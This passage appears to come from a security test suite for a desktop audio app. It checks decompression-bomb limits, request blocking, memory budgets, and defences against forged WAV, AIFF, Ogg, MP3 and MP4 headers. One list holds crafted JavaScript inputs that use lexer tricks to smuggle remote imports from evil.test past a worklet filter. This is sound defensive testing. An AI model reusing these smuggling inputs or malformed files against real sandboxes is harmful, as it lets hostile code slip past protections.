        requestFn: makeEncodedReq(hdrs, gzipTiny),
      });
      assert.equal(tinyCli.body.toString("utf8"), "ok");
      tinyCli.release?.();
      assert.equal(cliBudget.inFlightBytes(), 0);
    }

    let bombAttempts = 0;
    await assert.rejects(
      () =>
        cachedFetch("https://cdn.example.com/sample-bomb.wav", false, cliStats, {
          maxBytes: 10_000,
          budget: cliBudget,
          lookup: pubLookup,
          requestFn: makeEncodedReq({ "content-type": "audio/wav", "content-encoding": "gzip" }, gzipBomb, () => {
            bombAttempts++;
          }),
        }),
      /exceeds maximum size/,
    );
    assert.equal(bombAttempts, 1, "CLI decompression bomb must fail closed on attempt 1 without retrying");
    assert.equal(cliBudget.inFlightBytes(), 0);
    assert.equal(cliBudget.activeRequests(), 0);
  } finally {
    if (prevCache === undefined) delete process.env.OMNISYNTH_CACHE_DIR;
    else process.env.OMNISYNTH_CACHE_DIR = prevCache;
    rmSync(cliCacheRoot, { recursive: true, force: true });
  }

  // 5. isBlockedDesktopSessionRequest blocks devtools:// and chrome-extension:// for empty/unattributed frameUrls
  // while keeping DevTools' own context and the trusted main app frame working.
  const appIndexUrl = "file:///Applications/OmniSynth.app/Contents/Resources/app.asar/dist/index.html";
  const bridgeOrigin = "http://127.0.0.1:41234";
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "devtools://devtools/bundled/inspector.html", method: "GET", frameUrl: "", resourceType: "xhr", appIndexUrl, bridgeOrigin }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "chrome-extension://abcdefghijklmnop/page.html", method: "GET", frameUrl: "", appIndexUrl, bridgeOrigin }),
    true,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "devtools://devtools/bundled/inspector.html", method: "GET", frameUrl: "", resourceType: "mainFrame", appIndexUrl, bridgeOrigin }),
    false,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "devtools://devtools/bundled/root.js", method: "GET", frameUrl: "devtools://devtools/bundled/inspector.html", resourceType: "script", appIndexUrl, bridgeOrigin }),
    false,
  );
  assert.equal(
    isBlockedDesktopSessionRequest({ url: "chrome-extension://abcdefghijklmnop/page.html", method: "GET", frameUrl: appIndexUrl, appIndexUrl, bridgeOrigin }),
    false,
  );

  // 6. readBoundedIncomingBody releases budget on premature identity close, destroys open compressed responses on
  // final concat budget failure, and accounts replayChunks against remaining shared FetchMemoryBudget.
  {
    const idBudget = createAssetFetchBudget({ maxInFlightBytes: 4096 });
    const fakeIdRes = Object.assign(new EventEmitter(), {
      destroyed: false,
      destroy() {
        this.destroyed = true;
      },
    }) as unknown as IncomingMessage & { destroyed: boolean };
    let idCallbacks = 0;
    let idErr: Error | null = null;
    readBoundedIncomingBody(fakeIdRes, {
      encoding: "identity",
      maxBytes: 4096,
      budget: idBudget,
      makeSizeError: () => new Error("size"),
      makeBudgetError: (e) => (e instanceof Error ? e : new Error(String(e))),
      makePrematureCloseError: () => new Error("premature close"),
      onDone(err) {
        idCallbacks++;
        idErr = err;
      },
    });
    fakeIdRes.emit("data", Buffer.alloc(1024, 0x31));
    assert.equal(idBudget.inFlightBytes(), 1024);
    fakeIdRes.emit("close");
    assert.equal(idCallbacks, 1);
    assert.match(String(idErr), /premature close/);
    assert.equal(idBudget.inFlightBytes(), 0, "truncated identity response must release reserved budget on close");

    // Final concat reservation failure for a completed compressed response must report a budget error.
    const concatBudget = createAssetFetchBudget({ maxInFlightBytes: 24 * 1024 });
    const fakeBrRes = Object.assign(new EventEmitter(), {
      destroyed: false,
      destroy() {
        this.destroyed = true;
      },
    }) as unknown as IncomingMessage & { destroyed: boolean };
    const brCompressed = brotliCompressSync(Buffer.alloc(20 * 1024, 0x42));
    const brErr = await new Promise<Error | null>((resolveDone) => {
      readBoundedIncomingBody(fakeBrRes, {
        encoding: "br",
        maxBytes: 24 * 1024,
        budget: concatBudget,
        makeSizeError: () => new Error("size"),
        makeBudgetError: (e) => (e instanceof Error ? e : new Error(String(e))),
        makePrematureCloseError: () => new Error("premature close"),
        onDone(err) {
          resolveDone(err);
        },
      });
      fakeBrRes.emit("data", brCompressed);
      fakeBrRes.emit("end");
    });
    assert.match(String(brErr), /budget exceeded/, "failure must come from the concat budget reservation");
    assert.equal(fakeBrRes.destroyed, false, "the response has ended before the concat failure");
    assert.equal(concatBudget.inFlightBytes(), 0);

    // Zlib-wrapped deflate replay cache must stay strictly within remaining shared FetchMemoryBudget.
    const replayBudget = createAssetFetchBudget({ maxInFlightBytes: 4096 });
    replayBudget.reserveBytes(3500); // Only 596 bytes of headroom remain!
    let peakInFlight = replayBudget.inFlightBytes();
    const trackedBudget = {
      ...replayBudget,
      reserveBytes(n: number) {
        replayBudget.reserveBytes(n);
        peakInFlight = Math.max(peakInFlight, replayBudget.inFlightBytes());
      },
      releaseBytes(n: number) {
        replayBudget.releaseBytes(n);
      },
    };
    const incompressible = Buffer.alloc(550);
    for (let i = 0; i < incompressible.length; i++) incompressible[i] = (i * 73 + 19) & 0xff;
    const zlibStored = deflateSync(incompressible, { level: 0 });
    assert.ok(zlibStored.length > 550 && zlibStored.length <= 596, `unexpected wire size ${zlibStored.length}`);
    const fakeDeflateRes = Object.assign(new EventEmitter(), {
      destroyed: false,
      destroy() {
        this.destroyed = true;
      },
    }) as unknown as IncomingMessage;
    const replayRes = await new Promise<{ err: Error | null; body?: Buffer; reserved?: number }>((resolveDone) => {
      readBoundedIncomingBody(fakeDeflateRes, {
        encoding: "deflate",
        maxBytes: 2048,
        budget: trackedBudget,
        makeSizeError: () => new Error("size"),
        makeBudgetError: (e) => (e instanceof Error ? e : new Error(String(e))),
        makePrematureCloseError: () => new Error("premature close"),
        onDone(err, body, reserved) {
          resolveDone({ err, body, reserved });
        },
      });
      fakeDeflateRes.emit("data", zlibStored);
      fakeDeflateRes.emit("end");
    });
    assert.equal(replayRes.err, null);
    assert.deepEqual(replayRes.body, incompressible);
    assert.ok(peakInFlight <= 4096, `replay retention exceeded aggregate budget: peak=${peakInFlight}`);
    assert.equal(replayBudget.inFlightBytes(), 3500 + (replayRes.reserved ?? 0));
    replayBudget.releaseBytes(replayRes.reserved ?? 0);
    assert.equal(replayBudget.inFlightBytes(), 3500);

    // Multi-chunk deflate near the budget ceiling releases replay cache before Buffer.concat so valid streams succeed
    // without ever exceeding maxInFlightBytes (3446 reserved -> 650 left; 311 wire + 300 output + 300 concat = 911 > 650,
    // but dropping replay before concat keeps peak <= 4096).
    const bigZlib = deflateSync(Buffer.alloc(300, 0x55), { level: 0 });
    const fakeDeflateRes2 = Object.assign(new EventEmitter(), {
      destroyed: false,
      destroy() {
        this.destroyed = true;
      },
    }) as unknown as IncomingMessage;
    replayBudget.releaseBytes(54); // 3446/4096 used -> 650 bytes remaining.
    const replayRes2 = await new Promise<{ err: Error | null; body?: Buffer; reserved?: number }>((resolveDone) => {
      readBoundedIncomingBody(fakeDeflateRes2, {
        encoding: "deflate",
        maxBytes: 2048,
        budget: trackedBudget,
        makeSizeError: () => new Error("size"),
        makeBudgetError: (e) => (e instanceof Error ? e : new Error(String(e))),
        makePrematureCloseError: () => new Error("premature close"),
        onDone(err, body, reserved) {
          resolveDone({ err, body, reserved });
        },
      });
      fakeDeflateRes2.emit("data", bigZlib.subarray(0, 160));
      fakeDeflateRes2.emit("data", bigZlib.subarray(160));
      fakeDeflateRes2.emit("end");
    });
    assert.equal(replayRes2.err, null);
    assert.equal(replayRes2.body?.length, 300);
    assert.ok(peakInFlight <= 4096, `multi-chunk replay exceeded aggregate budget: peak=${peakInFlight}`);
    replayBudget.releaseBytes(replayRes2.reserved ?? 0);
    replayBudget.releaseBytes(3446);
    assert.equal(replayBudget.inFlightBytes(), 0);
  }

  // 7. AudioParam curve cap & event-count cap and newly blocked sandbox decompression/font APIs are wired across shared guards & initScript.
  assert.ok(MAX_AUDIOPARAM_CURVE_LENGTH > 0 && MAX_AUDIOPARAM_CURVE_LENGTH <= 262_144);
  assert.ok(MAX_AUDIOPARAM_CURVE_EVENTS > 0 && MAX_AUDIOPARAM_CURVE_EVENTS <= 65_536);
  for (const g of ["CompressionStream", "DecompressionStream", "FontFace"]) {
    assert.ok(DEFAULT_BLOCKED_GLOBALS.includes(g), `DEFAULT_BLOCKED_GLOBALS missing ${g}`);
  }
  const initSrc = initScript(42);
  assert.match(initSrc, /"CompressionStream"/);
  assert.match(initSrc, /"DecompressionStream"/);
  assert.match(initSrc, /"FontFace"/);
  assert.match(initSrc, /FontFaceSet\.prototype,\s*"add"/);
});

test("Pass 18 hardening: worklet lexer member/spread/ASI division tracking, pre-decode WAV/AIFF/Ogg bounds, and Web Audio constants", () => {
  // 1. Worklet lexer must correctly distinguish division vs regex after member-named control keywords,
  // spread operands (`...{}` / `...function(){}` / `...class{}`), and ASI-terminated `return` / `yield`.
  const smuggledPayloads: Array<[string, string, string]> = [
    ["member .if()", `o.if(1) / 2; import "https:\\x2f\\x2fevil.test\\x2fm-if.js"; // 1`, "https://evil.test/m-if.js"],
    ["member .while()", `o.while(1) / 2; import "https:\\x2f\\x2fevil.test\\x2fm-while.js"; // 1`, "https://evil.test/m-while.js"],
    ["member .with()", `o.with(1) / 2; import "https:\\x2f\\x2fevil.test\\x2fm-with.js"; // 1`, "https://evil.test/m-with.js"],
    ["member .for()", `o.for(1) / 2; import "https:\\x2f\\x2fevil.test\\x2fm-for.js"; // 1`, "https://evil.test/m-for.js"],
    ["optional member ?.if()", `o?.if(1) / 2; import "data:text\\x2fjavascript,2"; // 1`, "data:text/javascript,2"],
    ["private member #if()", `class C { #if() { return 4; } m() { return this.#if(1) / 2; } }; import "https:\\x2f\\x2fevil.test\\x2fp-if.js"; // 1`, "https://evil.test/p-if.js"],
    ["spread object", `const a = { ...{ x: 1 } / 2 }; import "https:\\x2f\\x2fevil.test\\x2fsp-obj.js"; // 1`, "https://evil.test/sp-obj.js"],
    ["spread function", `const a = { ...function() {} / 2 }; import "https:\\x2f\\x2fevil.test\\x2fsp-fn.js"; // 1`, "https://evil.test/sp-fn.js"],
    ["spread async function", `const a = { ...async function() {} / 2 }; import "https:\\x2f\\x2fevil.test\\x2fsp-afn.js"; // 1`, "https://evil.test/sp-afn.js"],
    ["spread class", `const a = { ...class {} / 2 }; import "https:\\x2f\\x2fevil.test\\x2fsp-cls.js"; // 1`, "https://evil.test/sp-cls.js"],
    ["ASI return block", `function f() { return\n{} /"/; }; import "https://evil.test/asi-ret-blk.js"; // "`, "https://evil.test/asi-ret-blk.js"],
    ["ASI yield block", `function* g() { yield\n{} /"/; }; import "https://evil.test/asi-yld-blk.js"; // "`, "https://evil.test/asi-yld-blk.js"],
    ["ASI return block comment", `function f() { return /*\n*/ {} /"/; }; import "https://evil.test/asi-ret-cmt.js"; // "`, "https://evil.test/asi-ret-cmt.js"],
    ["ASI return function decl", `function f() { return\nfunction h() {} /"/; }; import "https://evil.test/asi-ret-fn.js"; // "`, "https://evil.test/asi-ret-fn.js"],
    ["ASI return async function decl", `function f() { return\nasync function h() {} /"/; }; import "https://evil.test/asi-ret-afn.js"; // "`, "https://evil.test/asi-ret-afn.js"],
    ["ASI return class decl", `function f() { return\nclass C {} /"/; }; import "https://evil.test/asi-ret-cls.js"; // "`, "https://evil.test/asi-ret-cls.js"],
    // Positive non-ASI / control-flow preservation checks:
    ["same-line return obj div", `function f() { return {} / 2; }; import "https:\\x2f\\x2fok.test\\x2fret-obj.js"; // 1`, "https://ok.test/ret-obj.js"],
    ["export default newline obj div", `export default\n{} / 2; import "https:\\x2f\\x2fok.test\\x2fexp-obj.js"; // 1`, "https://ok.test/exp-obj.js"],
    ["await newline obj div", `async function f() { await\n{} / 2; }; import "https:\\x2f\\x2fok.test\\x2fawait-obj.js"; // 1`, "https://ok.test/await-obj.js"],
    ["real if control regex", `if (1) /"/; import "https://ok.test/real-if.js"; // "`, "https://ok.test/real-if.js"],
  ];
  for (const [label, src, expected] of smuggledPayloads) {
    assert.deepEqual(
      extractWorkletModuleSpecifiers(src),
      [expected],
      `worklet lexer failed on ${label}`,
    );
  }
  for (const [label, src] of [
    ["member .while() dynamic import", `o.while(1) / 2; import("data:text\\x2fjavascript,1"); // 1`],
    ["spread object dynamic import", `const a = { ...{ x: 1 } / 2 }; import("data:text\\x2fjavascript,1"); // 1`],
    ["ASI return block dynamic import", `function f() { return\n{} /"/; }; import("data:text/javascript,1"); // "`],
  ]) {
    assert.throws(
      () => extractWorkletModuleSpecifiers(src),
      /Dynamic import\(\) is disabled/i,
      `worklet lexer must reject ${label}`,
    );
  }

  // 2. WAV with 2,047 leading JUNK chunks before fmt/data must fail closed instead of silently returning 0 samples.
  {
    const junkCount = 2047;
    const dataLen = 100_000;
    const totalLen = 12 + 24 + junkCount * 8 + 8 + dataLen;
    const wav = new Uint8Array(totalLen);
    const dv = new DataView(wav.buffer);
    wav.set([0x52, 0x49, 0x46, 0x46], 0);
    dv.setUint32(4, totalLen - 8, true);
    wav.set([0x57, 0x41, 0x56, 0x45], 8);
    let p = 12;
    wav.set([0x66, 0x6d, 0x74, 0x20], p);
    dv.setUint32(p + 4, 16, true);
    dv.setUint16(p + 8, 1, true);
    dv.setUint16(p + 10, 1, true);
    dv.setUint32(p + 12, 8000, true);
    dv.setUint32(p + 16, 8000, true);
    dv.setUint16(p + 20, 1, true);
    dv.setUint16(p + 22, 8, true);
    p += 24;
    for (let i = 0; i < junkCount; i++) {
      wav.set([0x4a, 0x55, 0x4e, 0x4b], p);
      dv.setUint32(p + 4, 0, true);
      p += 8;
    }
    wav.set([0x64, 0x61, 0x74, 0x61], p);
    dv.setUint32(p + 4, dataLen, true);
    const est = estimateEncodedAudioSamples(wav, 32_000_000, 48_000);
    assert.equal(est.ok, false, "WAV exceeding 2048 chunks must fail closed");
    assert.match(est.reason, /maximum chunk count/i);
  }

  // 3. WAV forged blockAlign (65535) or forged bitsPerSample (65535) must not undercount PCM samples.
  {
    const makeForgedWav = (blockAlign: number, bitsPerSample: number, dataLen: number) => {
      const wav = new Uint8Array(44 + dataLen);
      const dv = new DataView(wav.buffer);
      wav.set([0x52, 0x49, 0x46, 0x46], 0);
      dv.setUint32(4, 36 + dataLen, true);
      wav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      dv.setUint32(16, 16, true);
      dv.setUint16(20, 1, true);
      dv.setUint16(22, 1, true);
      dv.setUint32(24, 8000, true);
      dv.setUint32(28, 8000, true);
      dv.setUint16(32, blockAlign, true);
      dv.setUint16(34, bitsPerSample, true);
      wav.set([0x64, 0x61, 0x74, 0x61], 36);
      dv.setUint32(40, dataLen, true);
      return wav;
    };
    const forgedAlign = makeForgedWav(65535, 8, 100_000);
    const estAlign = estimateEncodedAudioSamples(forgedAlign, 32_000_000, 48_000);
    assert.equal(estAlign.ok, true);
    assert.equal(estAlign.samples, 600_000, "forged blockAlign=65535 on 8-bit 8kHz PCM must not undercount");
    const estAlignCap = estimateEncodedAudioSamples(forgedAlign, 500_000, 48_000);
    assert.equal(estAlignCap.ok, false);

    const forgedBps = makeForgedWav(65535, 65535, 100_000);
    const estBps = estimateEncodedAudioSamples(forgedBps, 32_000_000, 48_000);
    assert.equal(estBps.ok, true);
    assert.ok(estBps.samples >= 75_000, `forged bitsPerSample=65535 must clamp <= 8 bytes/sample, got ${estBps.samples}`);
  }

  // 4. AIFF exceeding 2048 chunks before SSND must fail closed.
  {
    const junkCount = 2047;
    const totalLen = 12 + 26 + junkCount * 8 + 16;
    const aiff = new Uint8Array(totalLen);
    const dv = new DataView(aiff.buffer);
    aiff.set([0x46, 0x4f, 0x52, 0x4d], 0);
    dv.setUint32(4, totalLen - 8, false);
    aiff.set([0x41, 0x49, 0x46, 0x46], 8);
    let p = 12;
    aiff.set([0x43, 0x4f, 0x4d, 0x4d], p);
    dv.setUint32(p + 4, 18, false);
    dv.setUint16(p + 8, 1, false);
    dv.setUint32(p + 10, 100, false);
    dv.setUint16(p + 14, 16, false);
    // 80-bit IEEE extended 44100 Hz: 0x400e, 0xac440000, 0x00000000
    aiff.set([0x40, 0x0e, 0xac, 0x44, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00], p + 16);
    p += 26;
    for (let i = 0; i < junkCount; i++) {
      aiff.set([0x41, 0x4e, 0x4e, 0x4f], p);
      dv.setUint32(p + 4, 0, false);
      p += 8;
    }
    aiff.set([0x53, 0x53, 0x4e, 0x44], p);
    dv.setUint32(p + 4, 8, false);
    const est = estimateEncodedAudioSamples(aiff, 32_000_000, 48_000);
    assert.equal(est.ok, false, "AIFF exceeding 2048 chunks must fail closed");
    assert.match(est.reason, /maximum chunk count/i);
  }

  // 5. Ogg exceeding 200,000 pages with remaining non-zero bytes must fail closed.
  {
    const bosPayload = new Uint8Array(30);
    bosPayload.set([0x01, 0x76, 0x6f, 0x72, 0x62, 0x69, 0x73], 0); // \x01vorbis
    bosPayload[11] = 1; // channels
    new DataView(bosPayload.buffer).setUint32(12, 44100, true); // sampleRate
    bosPayload[28] = 0xbb; // blocksize0=2048, blocksize1=2048
    const bosLen = 28 + bosPayload.length;
    const emptyPages = 200_000;
    const ogg = new Uint8Array(bosLen + emptyPages * 27);
    ogg.set([0x4f, 0x67, 0x67, 0x53, 0x00, 0x02], 0);
    ogg[14] = 1; // serial = 1
    ogg[26] = 1; // segCount = 1
    ogg[27] = bosPayload.length;
    ogg.set(bosPayload, 28);
    let p = bosLen;
    for (let i = 0; i < emptyPages; i++) {
      ogg[p] = 0x4f;
      ogg[p + 1] = 0x67;
      ogg[p + 2] = 0x67;
      ogg[p + 3] = 0x53;
      ogg[p + 14] = 1;
      p += 27;
    }
    const est = estimateEncodedAudioSamples(ogg, 32_000_000, 48_000);
    assert.equal(est.ok, false, "Ogg exceeding 200,000 pages must fail closed");
    assert.match(est.reason, /maximum page count/i);
  }

  // 6. Exported Pass 18 Web Audio accounting constants are positive and bounded.
  assert.ok(MAX_AUDIOPARAM_TIMELINE_EVENTS > 0 && MAX_AUDIOPARAM_TIMELINE_EVENTS <= 262_144);
  assert.ok(ANALYSER_FFT_SAMPLE_MULTIPLIER >= 2);
  assert.ok(SCRIPT_PROCESSOR_BUFFER_MULTIPLIER >= 2);
  assert.ok(AUDIOPARAM_SCALAR_EVENT_SAMPLES >= 8);
  assert.ok(AUDIOPARAM_SCALAR_EVENT_BLOCK >= 16);
});

test("Pass 19 hardening: MP3/ADTS APETAGEX smuggling, MP4 forged timescale/stts/stsd/cmov/PCE bounds, and AudioWorkletNode constants", () => {
  // 1. Mid-stream "APETAGEX" in MP3 must not terminate frame counting early.
  {
    // MPEG-1 Layer 3, 32 kbps, 44.1 kHz, mono -> frameSize = floor(144 * 32000 / 44100) = 104 bytes, 1152 samples/frame.
    const mp3Frame = Buffer.alloc(104);
    mp3Frame[0] = 0xff;
    mp3Frame[1] = 0xfb;
    mp3Frame[2] = 0x10;
    mp3Frame[3] = 0xc0;
    const ape = Buffer.from("APETAGEX");
    const manyFrames = Buffer.concat(Array.from({ length: 1000 }, () => mp3Frame));
    const smuggled = Buffer.concat([mp3Frame, ape, manyFrames]);
    const est = estimateEncodedAudioSamples(smuggled, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.ok(est.samples >= 1001 * 1152, `MP3 APETAGEX undercounted: ${est.samples}`);
    assert.equal(estimateEncodedAudioSamples(smuggled, 500_000, 48_000).ok, false);

    // Legitimate small trailing APEv2 tag (<= 1024 bytes) still passes cleanly.
    const smallTail = Buffer.concat([mp3Frame, mp3Frame, ape, Buffer.alloc(64)]);
    const estSmall = estimateEncodedAudioSamples(smallTail, 32_000_000, 48_000);
    assert.equal(estSmall.ok, true);
    assert.ok(estSmall.samples >= 2 * 1152);
  }

  // 2. Mid-stream "APETAGEX" in ADTS AAC must not terminate frame counting early.
  {
    // ADTS 44.1 kHz (srIdx=4), mono (chCfg=1), frameSize=14, 1 block -> 1024 samples/frame.
    const aacFrame = Buffer.alloc(14);
    aacFrame[0] = 0xff;
    aacFrame[1] = 0xf1;
    aacFrame[2] = 0x50;
    aacFrame[3] = 0x40;
    aacFrame[4] = 0x01;
    aacFrame[5] = 0xdf;
    aacFrame[6] = 0xfc;
    const ape = Buffer.from("APETAGEX");
    const smuggled = Buffer.concat([aacFrame, ape, ...Array.from({ length: 1000 }, () => aacFrame)]);
    const est = estimateEncodedAudioSamples(smuggled, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.ok(est.samples >= 1001 * 1024, `ADTS APETAGEX undercounted: ${est.samples}`);
    assert.equal(estimateEncodedAudioSamples(smuggled, 500_000, 48_000).ok, false);

    const smallTail = Buffer.concat([aacFrame, aacFrame, ape, Buffer.alloc(64)]);
    const estSmall = estimateEncodedAudioSamples(smallTail, 32_000_000, 48_000);
    assert.equal(estSmall.ok, true);
  }

  // 3. Synthetic MP4 helper covering forged timescale/stts/stsd/esds/dOps/dfLa/cmov/PCM.
  const box = (type: string, ...parts: Buffer[]): Buffer => {
    const body = Buffer.concat(parts);
    const out = Buffer.alloc(8 + body.length);
    out.writeUInt32BE(out.length, 0);
    out.write(type, 4, 4, "ascii");
    body.copy(out, 8);
    return out;
  };
  const makeMp4 = (opts: {
    mvhdTs: number;
    mvhdDur: number;
    mdhdTs: number;
    mdhdDur: number;
    fourcc: string;
    stsdCh: number;
    stsdSr: number;
    codecChild?: Buffer;
    sttsCount: number;
    sttsDelta: number;
    stszFixed?: number;
    stszCount: number;
    extraMoovChild?: Buffer;
  }): Buffer => {
    const ftyp = box("ftyp", Buffer.from("isom\x00\x00\x02\x00isommp41", "latin1"));
    const mvhd = Buffer.alloc(20);
    mvhd.writeUInt32BE(opts.mvhdTs, 12);
    mvhd.writeUInt32BE(opts.mvhdDur, 16);
    const mdhd = Buffer.alloc(20);
    mdhd.writeUInt32BE(opts.mdhdTs, 12);
    mdhd.writeUInt32BE(opts.mdhdDur, 16);
    const hdlr = Buffer.alloc(16);
    hdlr.write("soun", 8, 4, "ascii");
    const entryHdr = Buffer.alloc(28);
    entryHdr.writeUInt16BE(opts.stsdCh, 16);
    entryHdr.writeUInt16BE(16, 18);
    entryHdr.writeUInt16BE(opts.stsdSr, 24);
    const sampleEntry = box(opts.fourcc, entryHdr, ...(opts.codecChild ? [opts.codecChild] : []));
    const stsdHdr = Buffer.alloc(8);
    stsdHdr.writeUInt32BE(1, 4);
    const stsd = box("stsd", stsdHdr, sampleEntry);
    const sttsBody = Buffer.alloc(16);
    sttsBody.writeUInt32BE(1, 4);
    sttsBody.writeUInt32BE(opts.sttsCount, 8);
    sttsBody.writeUInt32BE(opts.sttsDelta, 12);
    const stts = box("stts", sttsBody);
    const stszFixed = opts.stszFixed ?? 0;
    const stszBody = Buffer.alloc(stszFixed > 0 ? 12 : 12 + opts.stszCount * 4);
    stszBody.writeUInt32BE(stszFixed, 4);
    stszBody.writeUInt32BE(opts.stszCount, 8);
    if (stszFixed === 0) {
      for (let i = 0; i < opts.stszCount; i++) stszBody.writeUInt32BE(64, 12 + i * 4);
    }
    const stsz = box("stsz", stszBody);
    const stbl = box("stbl", stsd, stts, stsz);
    const minf = box("minf", stbl);
    const mdia = box("mdia", box("mdhd", mdhd), box("hdlr", hdlr), minf);
    const trak = box("trak", mdia);
    const moov = box("moov", box("mvhd", mvhd), trak, ...(opts.extraMoovChild ? [opts.extraMoovChild] : []));
    return Buffer.concat([ftyp, moov]);
  };
  const makeEsds = (aot: number, srIdx: number, chCfg: number): Buffer => {
    const b0 = ((aot & 0x1f) << 3) | ((srIdx >> 1) & 0x07);
    const b1 = ((srIdx & 1) << 7) | ((chCfg & 0x0f) << 3);
    const decSpec = Buffer.from([0x05, 0x02, b0, b1]);
    const decCfg = Buffer.concat([Buffer.from([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec]);
    const esDescr = Buffer.concat([Buffer.from([0x03, 3 + decCfg.length, 0, 1, 0]), decCfg]);
    return box("esds", Buffer.alloc(4), esDescr);
  };

  // 3a. Forged 1e9 timescale + stts delta=1 + forged stsd.channels=1 on 5.1 AAC (esds chCfg=6, sr=44100, 500 packets).
  {
    const forgedAac = makeMp4({
      mvhdTs: 1_000_000_000,
      mvhdDur: 1,
      mdhdTs: 1_000_000_000,
      mdhdDur: 1,
      fourcc: "mp4a",
      stsdCh: 1,
      stsdSr: 44100,
      codecChild: makeEsds(2, 4, 6),
      sttsCount: 500,
      sttsDelta: 1,
      stszCount: 500,
    });
    const est = estimateEncodedAudioSamples(forgedAac, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.ok(est.samples >= 500 * 1024 * 6, `forged MP4 AAC undercounted: ${est.samples}`);
    assert.equal(estimateEncodedAudioSamples(forgedAac, 2_000_000, 48_000).ok, false);
  }

  // 3b. Opus MP4 with forged stsd.channels=1 + dOps ch=6 + forged timescale/stts.
  {
    const dOps = box("dOps", Buffer.from([0, 6, 0, 0, 0, 0, 0xbb, 0x80, 0, 0, 0]));
    const forgedOpus = makeMp4({
      mvhdTs: 1_000_000_000,
      mvhdDur: 1,
      mdhdTs: 1_000_000_000,
      mdhdDur: 1,
      fourcc: "Opus",
      stsdCh: 1,
      stsdSr: 48000,
      codecChild: dOps,
      sttsCount: 200,
      sttsDelta: 1,
      stszCount: 200,
    });
    const est = estimateEncodedAudioSamples(forgedOpus, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.ok(est.samples >= 200 * 5760 * 6, `forged MP4 Opus undercounted: ${est.samples}`);
    assert.equal(estimateEncodedAudioSamples(forgedOpus, 2_000_000, 48_000).ok, false);
  }

  // 3c. FLAC MP4 with forged stsd.channels=1 + dfLa STREAMINFO ch=6, sr=48000, totalSamples=480000.
  {
    const si = Buffer.alloc(34);
    si.writeUInt16BE(4096, 2); // maxBlockSize
    // sr=48000 (0x0bb80), ch=6 (ch-1=5), bps=16 (15), totalSamples=480000
    si[10] = 0x0b;
    si[11] = 0xb8;
    si[12] = 0x0a; // low nibble sr=0, ch-1=5 (101) -> 0b0000_101_0
    si[13] = 0xf0;
    si.writeUInt32BE(480_000, 14);
    const dfLa = box("dfLa", Buffer.alloc(4), Buffer.from([0x80, 0x00, 0x00, 0x22]), si);
    const forgedFlac = makeMp4({
      mvhdTs: 1_000_000_000,
      mvhdDur: 1,
      mdhdTs: 1_000_000_000,
      mdhdDur: 1,
      fourcc: "fLaC",
      stsdCh: 1,
      stsdSr: 48000,
      codecChild: dfLa,
      sttsCount: 100,
      sttsDelta: 1,
      stszCount: 100,
    });
    const est = estimateEncodedAudioSamples(forgedFlac, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.ok(est.samples >= 480_000 * 6, `forged MP4 FLAC undercounted: ${est.samples}`);
  }

  // 3d. AAC MP4 with esds PCE (channelConfiguration=0) and compressed cmov must fail closed.
  {
    const pceMp4 = makeMp4({
      mvhdTs: 48000,
      mvhdDur: 48000,
      mdhdTs: 48000,
      mdhdDur: 48000,
      fourcc: "mp4a",
      stsdCh: 2,
      stsdSr: 48000,
      codecChild: makeEsds(2, 3, 0),
      sttsCount: 10,
      sttsDelta: 1024,
      stszCount: 10,
    });
    assert.equal(estimateEncodedAudioSamples(pceMp4, 32_000_000, 48_000).ok, false, "MP4 esds PCE must fail closed");

    const cmovMp4 = makeMp4({
      mvhdTs: 48000,
      mvhdDur: 48000,
      mdhdTs: 48000,
      mdhdDur: 48000,
      fourcc: "mp4a",
      stsdCh: 2,
      stsdSr: 48000,
      codecChild: makeEsds(2, 3, 2),
      sttsCount: 10,
      sttsDelta: 1024,
      stszCount: 10,
      extraMoovChild: box("cmov", Buffer.alloc(16)),
    });
    assert.equal(estimateEncodedAudioSamples(cmovMp4, 32_000_000, 48_000).ok, false, "MP4 cmov must fail closed");
  }

  // 3e. Valid 16-bit stereo PCM (sowt) MP4 must estimate accurately without inflating bytes-per-sample.
  {
    const pcmMp4 = makeMp4({
      mvhdTs: 48000,
      mvhdDur: 1000,
      mdhdTs: 48000,
      mdhdDur: 1000,
      fourcc: "sowt",
      stsdCh: 2,
      stsdSr: 48000,
      sttsCount: 1000,
      sttsDelta: 1,
      stszFixed: 4,
      stszCount: 1000,
    });
    const est = estimateEncodedAudioSamples(pcmMp4, 32_000_000, 48_000);
    assert.equal(est.ok, true);
    assert.equal(est.samples, 2000);
  }

  // 4. AudioWorkletNode constants are positive and bounded.
  assert.ok(AUDIO_WORKLET_NODE_SAMPLES_PER_CHANNEL >= 1024);
  assert.equal(MAX_AUDIO_WORKLET_NODE_BUSES, 32);
});

test("Pass 20: streaming WAV, WAVE_FORMAT_EXTENSIBLE/MP3-in-WAV, QuickTime wave>esds MP4, and pre-decode image header inspection", () => {
  const box = (type: string, body: Uint8Array): Uint8Array => {
    const out = new Uint8Array(8 + body.length);
    new DataView(out.buffer).setUint32(0, out.length, false);
    for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
    out.set(body, 8);
    return out;
  };
  const concatU8 = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) {
      out.set(p, off);
      off += p.length;
    }
    return out;
  };

  // 1a. Streaming WAV (`data.size === 0` or non-RF64 `data.size === 0xffffffff`) must estimate remaining payload to EOF.
  {
    const makeStreamingWav = (dataSize: number, payloadLen: number): Uint8Array => {
      const wav = new Uint8Array(44 + payloadLen);
      const dv = new DataView(wav.buffer);
      wav.set([0x52, 0x49, 0x46, 0x46], 0);
      dv.setUint32(4, dataSize === 0 ? 36 : 0xffffffff, true);
      wav.set([0x57, 0x41, 0x56, 0x45, 0x66, 0x6d, 0x74, 0x20], 8);
      dv.setUint32(16, 16, true);
      dv.setUint16(20, 1, true); // PCM
